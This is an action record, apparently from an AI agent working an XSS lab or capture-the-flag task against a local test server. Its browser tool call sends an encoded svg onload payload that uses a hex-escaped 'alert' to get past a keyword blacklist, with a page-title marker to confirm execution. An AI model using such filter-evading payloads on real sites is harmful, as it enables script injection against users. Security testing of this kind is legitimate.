# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 改用\x61lert转义绕过黑名单并用title标记捕获执行证据

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 预期弹窗阻塞导致导航超时；随后用 get title / press Enter 验证执行证据","directly_call_identifier":"alert_bypass_hex_payload","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"ai-browser","timeout":10,"url":"http://127.0.0.1:32863/page?name=%3Csvg%20onload%3Ddocument.title%3D%27XSSDONE%27%3Bwindow%5B%27%5Cx61lert%27%5D(%27XSS%27)%3E"},"human_readable_thought":"改用\\x61lert转义绕过黑名单并用title标记捕获执行证据","identifier":"test_hex_alert_bypass","next_movements":[{"content":"用 \\x61lert 十六进制转义绕过 alert 黑名单，title 标记法捕获执行证据：先 open（弹窗阻塞预期超时），再 get title 确认 'XSSDONE' 与弹窗执行","id":"test_payloads_browser","op":"doing"}],"server_name":""}
```

